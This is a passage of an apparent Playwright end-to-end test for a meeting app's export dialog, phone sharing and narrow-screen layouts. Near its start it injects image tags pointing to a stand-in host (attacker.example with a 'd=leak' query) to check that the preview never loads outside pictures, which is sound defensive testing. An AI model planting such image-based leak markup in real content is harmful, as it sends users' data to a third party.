    await p.route('https://attacker.example/**', (r) => { away.push(r.request().url()); return r.fulfill({ status: 200, contentType: 'image/png', body: chartPng(10, 10) }) })
    await p.route('**/api/meetings/export/combined**', async (r) => {
      const res = await r.fetch()
      const j = await res.json()
      await r.fulfill({ response: res, json: { ...j, markdown: `${j.markdown}\n\n<img src="https://attacker.example/a.png?d=leak">\n\n![chart](https://attacker.example/b.png?d=leak)\n` } })
    })
    await dlg.locator('.mt-x-preview-btn').click()
    const pv = await settle(async () => { const x = await dlg.locator('.mt-x-preview').innerText().catch(() => ''); return /Contents/.test(x) && WS.every((w) => x.includes(w.title)) && x })
    ok(!!pv, 'Preview: the combined summary, as it would go in', pv || await dlg.locator('.mt-x-preview').innerText().catch(() => ''))
    await sleep(800)
    ok(!away.length && !(await dlg.locator('.mt-x-preview img[src*="attacker"]').count()), 'Preview: a picture from elsewhere in it is never loaded', away)
    await p.unroute('**/api/meetings/export/combined**')
    await p.unroute('https://attacker.example/**')
    await shot(p, `${tag}export-dialog`)
    await dlg.locator('.mt-x-preview-btn').click()
    // Cancel while it's made: nothing left.
    await dlg.locator('.mt-x-go').click()
    const going = await settle(async () => { const x = await dlg.locator('.mt-x-job').innerText().catch(() => ''); return /Writing|Adding|Starting/.test(x) && x }, 30000)
    ok(!!going, 'Save zip: how far it\'s got, by step', going)
    await shot(p, `${tag}export-progress`)
    await dlg.locator('.mt-x-job button', { hasText: 'Cancel' }).click()
    const stopped = await said(/^Stopped\. Nothing was saved\.$/, 5000)
    const clean = await until(() => !leftovers().length && !zipsIn().length, 10000, 100)
    ok(!!stopped && !!clean, 'Cancel: stopped at once, nothing saved, and nothing half-written left', { stopped, left: leftovers(), zips: zipsIn() })
    // And made.
    await dlg.locator('.mt-x-go').click()
    const saved = await said(/^Saved to ~?.*\.zip · /, 120000)
    const name = zipsIn()[0]
    ok(!!saved && /^Design workshop \(.+\)\.zip$/.test(name || '') && saved.includes(name), 'then made: where it went, named by the folder and its dates', { saved, name })
    ok(await dlg.locator('.mt-x-said button', { hasText: /Show in (Finder|Explorer|file manager)/ }).isVisible() && await dlg.locator('.mt-x-said button', { hasText: /^Open$/ }).isVisible(), 'with Show in Finder and Open')
    const after = (await dlg.locator('.mt-x-acts button').allInnerTexts()).map((x) => x.trim())
    ok(after.join('|') === 'Done' && !(await dlg.locator('.mt-x-go').count()), 'saved: Done in Save\'s place, so it isn\'t saved twice by mistake', after)
    await shot(p, `${tag}export-saved`)
    if (name) {
      const z = await unzip(path.join(notes, name))
      ok(z['00 Combined summary.docx'] && WS.every((w) => z[`${folderOf(w)}/Summary.docx`]) && z[`${folderOf(W1)}/Screen video.mp4`], 'the zip it made: the combined summary and each meeting\'s folder', Object.keys(z))
      fs.rmSync(path.join(notes, name))
    }
    await dlg.locator('.mt-x-done').click()
    ok(!!(await settle(async () => !(await dlg.count()))), 'Done closes it')
  })
  await part('a folder tab\'s right-click', async () => {
    await home.locator('.mt-places button[data-folder="Design workshop"]').click({ button: 'right' })
    const items = await p.locator('.ctx-menu button').allInnerTexts()
    ok(items.map((x) => x.trim()).join('|') === 'Export…|Rename…', 'right-click a folder\'s tab: Export… and Rename…', items)
    await p.locator('.ctx-menu button', { hasText: 'Rename…' }).click()
    const box = p.locator('.mt-dialog input[aria-label="Folder name"]')
    await box.fill('Design workshop, December')
    await p.locator('.mt-dialog button[type="submit"]', { hasText: 'Rename' }).click()
    const renamed = await settle(async () => (await home.locator('.mt-places button[data-folder="Design workshop, December"][aria-selected="true"]').count()) > 0 && (await api('/meetings')).meetings.filter((m) => m.folder === 'Design workshop, December').length === 3)
    ok(!!renamed, 'Rename…: the tab and every meeting in it, the tab still picked')
  })
  await part('one meeting', async () => {
    // (Without its Smart Summary: written first, as a zip's are.)
    fs.rmSync(path.join(dirOf(W1.id), 'smart.json'), { force: true })
    await mrow(W1.title).locator('.mt-row-open').click({ button: 'right' })
    const items = await p.locator('.ctx-menu button').allInnerTexts()
    ok(items.includes('Export…'), 'right-click a meeting: Export…', items)
    await p.locator('.ctx-menu button', { hasText: /^Export…$/ }).click()
    await dlg.locator('.mt-x-parts').waitFor({ timeout: 15000 })
    const pkg = await dlg.locator('button[data-pkg][aria-checked="true"]').getAttribute('data-pkg')
    const parts = await dlg.locator('.mt-x-row').evaluateAll((els) => els.map((e) => e.dataset.part))
    ok(pkg === 'doc' && parts.join() === 'summary,transcript,notes', 'one meeting: one document to start with, and only what a document holds', { pkg, parts })
    const smartLine = await dlg.locator('.mt-x-smart').innerText().catch(() => '')
    ok(/^1 meeting has no Smart Summary yet\. It's written first, with gpt-5\.$/i.test(smartLine.trim()), 'its Smart Summary missing: said, with the model, before it starts', smartLine)
    await dlg.locator('.mt-x-go').click()
    const saved = await said(/^Saved to .*\.docx/, 90000)
    const want = `${W1.title} (${W1.at.getDate()} ${MON[W1.at.getMonth()]} ${W1.at.getFullYear()}).docx`
    ok(!!saved && fs.existsSync(path.join(notes, want)), 'Save as Word: one document, named by the meeting and its day', { saved, want, files: fs.readdirSync(notes) })
    if (fs.existsSync(path.join(notes, want))) {
      const text = await docxText(fs.readFileSync(path.join(notes, want)))
      ok(/Welcome to day one/.test(text) && /Research first\./.test(text) && /To agree the price and the beta date for Design workshop – day 1\./.test(text) && fs.existsSync(path.join(dirOf(W1.id), 'smart.json')), 'its Smart Summary written first and in it, with its notes and transcript', text.slice(0, 400))
    }
    await p.keyboard.press('Escape')
    ok(!errors.length, 'no page errors at a desk', errors)
  })
  await ctx.close()
  // Dark, for a look.
  await part('dark', async () => {
    const dark = await page(b, kit.url, { mode: 'dark', theme: 'midnight', store: { 'cc-rail-meetings': true }, before: noServiceWorker })
    await dark.p.locator('.rail-nav-btn', { hasText: 'Meetings' }).click()
    await dark.p.waitForSelector('.mt-home .mt-row', { timeout: 15000 })
    await dark.p.locator('.mt-places button[data-folder="Design workshop, December"]').click()
    await dark.p.locator('.mt-folder-row').waitFor({ timeout: 5000 })
    await shot(dark.p, `${tag}export-folder-tab-dark`)
    await dark.p.locator('.mt-folder-export').click()
    await dark.p.locator('.mt-dialog .mt-x-parts').waitFor({ timeout: 15000 })
    await sleep(200)
    await shot(dark.p, `${tag}export-dialog-dark`)
    // Saved, in dark too.
    await dark.p.locator('.mt-dialog .mt-x-go').click()
    const savedDark = await until(async () => /^Saved to /.test(await dark.p.locator('.mt-x-said').innerText().catch(() => '')) && await dark.p.locator('.mt-x-done').isVisible(), 120000, 150)
    ok(!!savedDark, 'dark: saved, with Done')
    await sleep(200)
    await shot(dark.p, `${tag}export-saved-dark`)
    for (const z of zipsIn()) fs.rmSync(path.join(notes, z), { force: true })
    ok(!dark.errors.length, 'no page errors in dark', dark.errors)
    await dark.ctx.close()
  })

  // Every language at 320 px (3.28.0's packs), on a phone of this computer's: the dialog's rows,
  // choices and buttons each hold their words (Spanish's Resumen combinado beside Preview), nothing
  // runs off the side or is cut short (where it goes wraps), and Preview is a whole 44 px to tap.
  await part('every language at 320 px', async () => {
    const langs = ['en', ...fs.readdirSync(path.join(ROOT, 'src', 'i18n')).filter((f) => f.endsWith('.json')).map((f) => f.slice(0, -5))]
    const bad = {}
    for (const l of langs) {
      const ph = await page(b, kit.url, { phone: true, store: { 'cc-lang': l }, before: noServiceWorker })
      await ph.p.setViewportSize({ width: 320, height: 700 })
      await ph.p.locator('.tabbar [role="tab"][data-tab="meetings"]').click({ timeout: 15000 })
      await ph.p.waitForSelector('.mt-home .mt-row', { timeout: 15000 })
      if (await ph.p.locator('.aic-back .aic-yes').isVisible().catch(() => false)) await ph.p.locator('.aic-back .aic-yes').click()
      await ph.p.locator('.mt-places button[data-folder="Design workshop, December"]').click({ timeout: 5000 })
      await ph.p.locator('.mt-folder-row .mt-folder-export').click({ timeout: 5000 })
      await ph.p.locator('.mt-dialog .mt-x-parts').waitFor({ timeout: 15000 })
      await ph.p.evaluate(() => document.fonts.ready)
      // (What's on the screen at the top, then scrolled to the end: phoneFaults looks only at what shows.)
      const look = async () => {
        const at = async () => { const f = await phoneFaults(ph.p, '.mt-dialog'); return Object.fromEntries(['wider', 'sideways', 'cut', 'small'].filter((k) => f[k]).map((k) => [k, f[k]])) }
        const top = await at()
        await ph.p.$eval('.mt-dialog', (d) => { d.scrollTop = d.scrollHeight })
        await sleep(150)
        const end = await at()
        await ph.p.$eval('.mt-dialog', (d) => { d.scrollTop = 0 })
        const pv = await ph.p.locator('.mt-dialog .mt-x-preview-btn').boundingBox()
        return { spill: await spills(ph.p, '.mt-dialog'), sideways: await ph.p.$eval('.mt-dialog', (d) => d.scrollWidth - d.clientWidth), top, end, preview: pv && [Math.round(pv.width), Math.round(pv.height)] }
      }
      for (const pkg of ['zip', 'doc']) {
        await ph.p.locator(`.mt-dialog button[data-pkg="${pkg}"]`).click()
        await sleep(200)
        const x = await look()
        if (x.spill.length || x.sideways > 1 || Object.keys(x.top).length || Object.keys(x.end).length || !x.preview || x.preview[0] < 44 || x.preview[1] < 44) bad[`${l} ${pkg}`] = x
      }
      if (l === 'es' || l === 'de') await shot(ph.p, `${tag}export-phone-320-${l}`)
      await ph.ctx.close()
    }
    ok(!Object.keys(bad).length, '320 px, in every language: the dialog holds its words, nothing off the side or cut short, Preview a whole 44 px', bad)
  })

  // ---------- On a phone ----------
  ok(!!(await until(async () => (await api('/relay')).online, 20000)), 'Studio is connected to its relay')
  const origin = new URL(relay.url).origin
  for (const mode of ['light', 'dark']) {
    await part(`${mode} phone`, async () => {
      const pctx = await b.newContext({ viewport: { width: 390, height: 844 }, isMobile: which === 'chromium', hasTouch: true, deviceScaleFactor: 2, colorScheme: mode })
      await pctx.addInitScript((look) => { try { localStorage.setItem('cc-toured', JSON.stringify({ desktop: true, phone: true })); localStorage.setItem('cc-appearance', JSON.stringify({ mode: look, theme: 'sky', text: 'm' })) } catch { /* no storage */ } }, mode)
      await phoneNotes(pctx)
      await pctx.addInitScript((o) => {
        if (window === window.top || location.origin !== o) return
        window.__shared = []
        Object.defineProperty(Navigator.prototype, 'canShare', { configurable: true, value: (d) => Array.isArray(d?.files) })
        Object.defineProperty(Navigator.prototype, 'share', { configurable: true, value: async (d) => { const f = d.files[0]; const buf = await f.arrayBuffer(); window.__shared.push({ name: f.name, type: f.type, size: buf.byteLength, head: String.fromCharCode(...new Uint8Array(buf.slice(0, 4))) }) } })
      }, origin)
      const perrors = []
      const code = (await api('/relay/pair', {})).pairing.code
      const pp = await pctx.newPage()
      pp.on('pageerror', (e) => { if (!browserNotice(e.message)) perrors.push(e.message) })
      await pp.goto(`${relay.url}/#pair=${code}`, { waitUntil: 'commit' })
      await pp.locator('#pair-go').click({ timeout: 15000 })
      const frame = () => pp.frames().find((fr) => fr !== pp.mainFrame() && fr.url().startsWith(relay.url))
      const opened = await until(() => frame()?.evaluate(() => fetch('/api/version').then((r) => r.ok)), 30000, 200)
      ok(!!opened, `${mode} phone: paired through the relay`, opened ? undefined : await phoneSaw(pp))
      if (!opened) { await pctx.close(); return }
      const phone = (await api('/relay')).devices.filter((d) => d.kind !== 'computer').sort((a, c) => String(a.addedAt).localeCompare(String(c.addedAt))).at(-1)
      await kit.you(`/relay/devices/${phone.id}/keep`, {})
      const f = frame()
      await f.locator('.tabbar button').first().waitFor({ timeout: 15000 })
      if (await f.locator('.aic-back .aic-yes').waitFor({ timeout: 3000 }).then(() => true, () => false)) await f.locator('.aic-back .aic-yes').click()
      await f.locator('.tabbar button', { hasText: 'Meetings' }).click({ timeout: 15000 })
      await f.waitForSelector('.mt-home .mt-row', { timeout: 20000 })
      const ph = f.locator('.mt-home')
      await f.locator('.mt-home-more').click()
      await f.locator('.menu .menu-item', { hasText: 'Select' }).first().click()
      await ph.locator('.mt-row', { hasText: W2.title }).first().locator('.mt-row-open').click()
      await ph.locator('.mt-row', { hasText: W3.title }).first().locator('.mt-row-open').click()
      const pbar = ph.locator('.mt-bulk')
      ok(!!(await until(async () => (await pbar.locator('.mt-bulk-n').innerText().catch(() => '')) === '2 meetings selected', 5000, 100)), `${mode} phone: two selected`)
      const bf = await phoneFaults(f, '.mt-home .mt-bulk')
      ok(!Object.keys(bf).length, `${mode} phone: the bar fits, Move to a folder in it`, bf)
      await shot(pp, `${tag}export-phone-bar-${mode}`)
      await pbar.locator('.mt-bulk-export').click()
      const pd = f.locator('.mt-dialog .mt-x')
      await pd.locator('.mt-x-parts').waitFor({ timeout: 15000 })
      const df = await phoneFaults(f, '.mt-dialog')
      ok(!Object.keys(df).length && /^Share…$/.test((await pd.locator('.mt-x-go').innerText()).trim()), `${mode} phone: the same dialog, fitting the phone, with Share…`, df)
      await shot(pp, `${tag}export-phone-dialog-${mode}`)
      if (mode === 'light') {
        // At 320 px: where it's made is said whole (it wraps), and nothing spills.
        await pp.setViewportSize({ width: 320, height: 700 })
        await f.evaluate(() => document.querySelector('.mt-x-where')?.scrollIntoView({ block: 'center' }))
        await sleep(200)
        const where = await f.$eval('.mt-x-where span', (e) => ({ text: e.textContent, over: e.scrollWidth - e.clientWidth }))
        const sp = await spills(f, '.mt-dialog')
        ok(where.text === 'Made on your computer, then sent to this phone' && where.over <= 1 && !sp.length, '320 px phone: where it\'s made said whole, wrapped rather than cut short, nothing spilling', { where, sp })
        await pp.setViewportSize({ width: 390, height: 844 })
        await pd.locator('.mt-x-go').click()
        const ready = await until(async () => { const s = await f.locator('.so-said').innerText().catch(() => ''); return /^Ready\. Tap Share/.test(s) && s }, 90000, 150)
        ok(!!ready && /Design workshop.*\.zip/.test(ready), 'phone: the zip is made on the computer, comes to the phone, then waits for a tap', ready || await f.locator('.so-sheet').innerText().catch(() => ''))
        await shot(pp, `${tag}export-phone-share`)
        await f.locator('.so-ready button').click().catch(() => {})
        const got = await until(async () => (await f.evaluate(() => window.__shared))[0], 10000, 150)
        ok(got?.head === 'PK\u0003\u0004' && /^Design workshop.*\.zip$/.test(got.name) && got.type === 'application/zip', 'and reaches the share sheet as a zip', got)
        ok(!zipsIn().length, 'nothing left in the notes folder for it')
        await f.locator('.so-x').click().catch(() => {})
        // Past 100 MB: asked first, with Save on the computer instead.
        const vj = path.join(dirOf(W2.id), 'videos.json')
        const keep = fs.readFileSync(vj, 'utf8')
        fs.writeFileSync(vj, JSON.stringify(JSON.parse(keep).map((v) => ({ ...v, bytes: 150e6 }))))
        if (!(await pbar.count())) { await f.locator('.mt-home-more').click(); await f.locator('.menu .menu-item', { hasText: 'Select' }).first().click(); await ph.locator('.mt-row', { hasText: W2.title }).first().locator('.mt-row-open').click() }
        await pbar.locator('.mt-bulk-export').click()
        await pd.locator('.mt-x-parts').waitFor({ timeout: 15000 })
        await pd.locator('.mt-x-go').click()
        const ask = await until(async () => { const x = await pd.locator('.mt-x-ask').innerText().catch(() => ''); return /This zip is about 150 MB: sending it to the phone may take a while\./.test(x) && x }, 8000, 100)
        ok(!!ask && await pd.locator('.mt-x-ask button', { hasText: 'Save on the computer' }).isVisible(), 'phone, past 100 MB: asked first, with Save on the computer instead', ask)
        await shot(pp, `${tag}export-phone-ask`)
        await pd.locator('.mt-x-ask button', { hasText: 'Save on the computer' }).click()
        const kept = await until(async () => { const x = await pd.locator('.mt-x-said').innerText().catch(() => ''); return /^Saved on your computer to .*\.zip/.test(x) && x }, 90000, 150)
        ok(!!kept && zipsIn().length === 1, 'Save on the computer: made there, and it says where', kept)
        for (const z of zipsIn()) fs.rmSync(path.join(notes, z))
        fs.writeFileSync(vj, keep)
      }
      ok(!perrors.length, `${mode} phone: no page errors`, perrors)
      await pctx.close()
    })
  }
} finally {
  await b.close()
  await kit?.stop()
  relay?.stop()
  model?.stop?.()
}
process.exit(done().fail ? 1 : 0)
